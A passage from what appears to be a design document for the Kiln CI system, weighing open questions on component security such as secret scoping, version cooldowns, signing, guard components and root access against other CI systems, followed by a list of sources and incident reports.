6. **`env:` on a `uses:` step.**
   - *Others:* GitHub allows it. Tekton refuses it.
   - *Recommendation:* allow it, for proxies, CA certificates and debugging. Refuse it only on steps whose secrets are released because of which component they run, so `LD_PRELOAD` can't hijack a trusted component.
7. **Cooldown default for third-party versions.**
   - *Others:* GitHub and GitLab have none. Renovate's `minimumReleaseAge` is opt-in, and its users commonly set 3–14 days.
   - *Recommendation:* 7 days for third-party components, 0 for first-party and the org's own, overridable per entry. `kiln components update <name> --now` skips the wait for an urgent fix and records why.
8. **Signing for components built on Kiln.**
   - *Others:* Tekton Chains signs with keys or keyless. Public Fulcio trusts GitHub and GitLab issuers only.
   - *Recommendation:* accept keyless signatures from known issuers and org keys. Revisit a Kiln-run Fulcio after OIDC (S6).
9. **Nesting step components.**
   - *Others:* GitHub allows 10 levels of composites. GitLab Functions allow `run:` lists with no stated limit.
   - *Recommendation:* not in C1. Templates cover composition. If nesting is added later, limit it to 3 levels and lock the closure.
10. **WASM run mode.**
    - *Others:* no CI does this. proto uses WASM for installers.
    - *Recommendation:* a spike after C1. Can `setup-go` run as a WASI component with HTTP and one preopened directory, on Linux and macOS, with the allowlist enforced? If yes, it becomes the default for setup and auth components.
11. **Should auth components write credentials for the whole job?**
    - *Others:* GitHub's `setup-node` with `registry-url` writes `.npmrc` for every later step.
    - *Recommendation:* an export that holds a secret lives only for the steps granted that secret, and is removed after them. The engine already writes and removes secret files per step. This needs care in the design.
12. **Required templates.**
    - *Others:* Azure has required template checks. GitLab has compliance pipelines.
    - *Recommendation:* record the origin on every compiled job now (it costs nothing), and design the policy with environments in milestone 4.

13. **Guard components.**
    - *Others:* GitHub has harden-runner, an action that takes root on the VM. Its self-hosted version is an agent installed on the machine. No CI system lets a pipeline declare a guard without root.
    - *Recommendation:* `guards:` on jobs, with `lifetime: job`, `NET_ADMIN` in the job's own network and `dns: true`, after C1. The first one is first-party `kiln/egress-guard`.
14. **Root for components on VM-per-job pools.**
    - *Others:* GitHub gives every step root on a throwaway VM.
    - *Recommendation:* `needs: { root: true }`, allowed only on pools that give each job its own VM and only for components the org lists. It's refused on shared container runners. It waits for the microVM executor.
15. **Who may require guards.**
    - *Others:* Azure's required template checks; harden-runner's paid policy store.
    - *Recommendation:* the org config repo sets the minimum (which jobs need which guard, in which mode), checked when the pipeline compiles.

## Sources

- GitHub: [SHA pinning and blocking policy, Aug 2025](https://github.blog/changelog/2025-08-15-github-actions-policy-now-supports-blocking-and-sha-pinning-actions/), [workflow lockfiles GA, Oct 2026](https://github.blog/changelog/2026-10-28-github-actions-workflow-lockfiles-are-generally-available/), [lockfile docs](https://docs.github.com/en/actions/concepts/security/workflow-dependency-lockfiles), [enforcing lockfiles](https://docs.github.com/en/enterprise-cloud@latest/actions/how-tos/administer/enforce-workflow-lockfiles), [Node 20 removed](https://github.blog/changelog/2026-09-24-node-20-is-no-longer-available-in-github-actions/), [avoiding duplication (limits)](https://docs.github.com/en/enterprise-server@3.13/actions/concepts/workflows-and-actions/avoiding-duplication)
- GitLab: [CI/CD components](https://docs.gitlab.com/ci/components), [Functions](https://docs.gitlab.com/ci/functions/), [creating Functions](https://docs.gitlab.com/ci/functions/create/), [2026 review of v19 features](https://vogel-johnson.com/blog/2026-06-23-advanced-gitlab-ci-features)
- Tekton: [StepActions](https://tekton.dev/docs/pipelines/stepactions/), [bundles resolver](https://tekton.dev/docs/pipelines/bundle-resolver/), [trusted resources](https://tekton.dev/docs/pipelines/trusted-resources/), [CVE-2026-25542](https://www.rapid7.com/db/vulnerabilities/cve-2026-25542/)
- Woodpecker: [plugins overview](https://woodpecker-ci.org/docs/usage/plugins/overview), [creating plugins](https://woodpecker-ci.org/docs/usage/plugins/creating-plugins), [secrets](https://woodpecker-ci.org/docs/usage/secrets)
- Concourse: [implementing resource types](https://concourse-ci.org/docs/resource-types/implementing/)
- Buildkite: [writing plugins](https://buildkite.com/docs/plugins/writing), [plugin management](https://buildkite.com/docs/pipelines/best-practices/plugin-management), [agent security](https://www.buildkite.com/docs/agent/securing)
- CircleCI: [orbs](https://circleci.com/docs/orbs/use/orb-intro), [Jan 2023 incident report](https://circleci.com/blog/jan-4-2023-incident-report)
- Dagger: [function cache control](https://dagger.io/blog/cache-control-for-modules/), [sandbox](https://docs.dagger.io/features/sandbox), [secrets](https://docs.dagger.io/features/secrets)
- Toolchains: [proto WASM plugins](https://moonrepo.dev/docs/proto/wasm-plugin), [aqua Cosign and SLSA](https://aquaproj.github.io/docs/reference/security/cosign-slsa)
- Azure Pipelines: [templates for security](https://learn.microsoft.com/en-us/azure/devops/pipelines/security/templates)
- StepSecurity: [harden-runner](https://github.com/step-security/harden-runner) (`aebdcf6`), [agent](https://github.com/step-security/agent) (`7c29a94`), read from source on 2026-11-27
- Earthly: [shutting down Earthly CI](https://earthly.dev/blog/shutting-down-earthly-ci/)
- Incidents: [Wiz on trivy-action / TeamPCP](https://www.wiz.io/blog/trivy-compromised-teampcp-supply-chain-attack), [Wiz on LiteLLM](https://www.wiz.io/blog/threes-a-crowd-teampcp-trojanizes-litellm-in-continuation-of-campaign), [Wiz hardening guide](https://www.wiz.io/blog/github-actions-security-guide), [GhostAction (Aviatrix)](https://aviatrix.ai/threat-research-center/ghostaction-github-actions-credential-theft-2026/), [wfx-loot (Techaeris)](https://techaeris.com/2026/11/12/github-actions-attack-hits-1835-repos/), [GitHub Actions Worm](https://www.paloaltonetworks.com/blog/cloud-security/github-actions-worm-dependencies/)
- Studies: [Delicheh, Decan, Mens, dependency network of actions](https://ceur-ws.org/Vol-3483/paper7.pdf), [marketplace study summary](https://www.helpnetsecurity.com/2024/07/25/risky-github-actions-workflows-video/), [security scanners for GitHub Actions (2026)](https://arxiv.org/html/2601.14455)
